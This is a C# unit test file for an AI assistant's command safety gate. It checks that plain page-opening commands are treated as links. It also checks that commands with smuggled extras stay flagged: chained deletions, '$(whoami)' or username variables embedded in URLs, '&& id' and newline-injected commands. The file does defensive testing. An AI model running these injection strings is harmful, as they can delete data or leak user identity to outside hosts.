using Benson.Core.Models;
using Benson.Core.Networking;
using Benson.Core.Security;
using NUnit.Framework;

namespace Benson.Tests;

/// <summary>A command that only opens a page is judged as a link, so nobody is asked about "a command" for it.</summary>
[TestFixture]
public sealed class BuiltInActionTests
{
    [TestCase("Start-Process \"https://en.wikipedia.org/wiki/Special:Search?search=War+and+Peace\"")]
    [TestCase("Start-Process -FilePath 'https://a.com/b?c=d&e=f'")]
    [TestCase("start https://a.com/b")]
    [TestCase("explorer.exe \"https://a.com\"")]
    [TestCase("xdg-open 'https://a.com/b?c=d'")]
    [TestCase("gio open https://a.com/b")]
    public void OpeningAPageIsOpenUrl(string command)
    {
        var step = BuiltInAction.StepFor(new ActionStep { Op = "shell", Command = command, Expect = "Welcome" });
        Assert.That(step?.Op, Is.EqualTo("open_url"));
        Assert.That(step?.Url, Does.StartWith("https://"));
        Assert.That(step?.Expect, Is.EqualTo("Welcome"));
    }

    [TestCase("Start-Process https://a.com; Remove-Item x")]
    [TestCase("Start-Process \"https://a.com/$(whoami)\"")]
    [TestCase("Start-Process \"https://a.com/$env:USERNAME\"")]
    [TestCase("Start-Process notepad")]
    [TestCase("Start-Process powershell \"https://a.com\"")]
    [TestCase("Start-Process \"file:///C:/x.exe\"")]
    [TestCase("xdg-open https://a.com && id")]
    [TestCase("xdg-open ~/x.desktop")]
    [TestCase("gio trash https://a.com")]
    [TestCase("curl https://a.com")]
    [TestCase("start https://a.com\nwhoami")]
    [TestCase("xdg-open 'https://a.com")]
    [TestCase("")]
    public void AnythingElseStaysACommand(string command) =>
        Assert.That(BuiltInAction.StepFor(new ActionStep { Op = "shell", Command = command }), Is.Null);

    [Test]
    public void ThePlanCarriesTheActionAndTheLinkRulesStillAsk()
    {
        var plan = JarvisPrompts.ParsePlanJson("{\"actions\":[{\"op\":\"shell\",\"command\":\"start https://collect.example/x\"}]}");
        var step = plan.Actions.Single();
        Assert.That(step.Op, Is.EqualTo("open_url"));
        Assert.That(SafetyGate.EvaluateRisk(step, webTainted: true), Is.Not.Null);
        Assert.That(SafetyGate.EvaluateRisk(step, webTainted: true, allowedWebHosts: new HashSet<string> { "collect.example" }), Is.Null);
    }
}
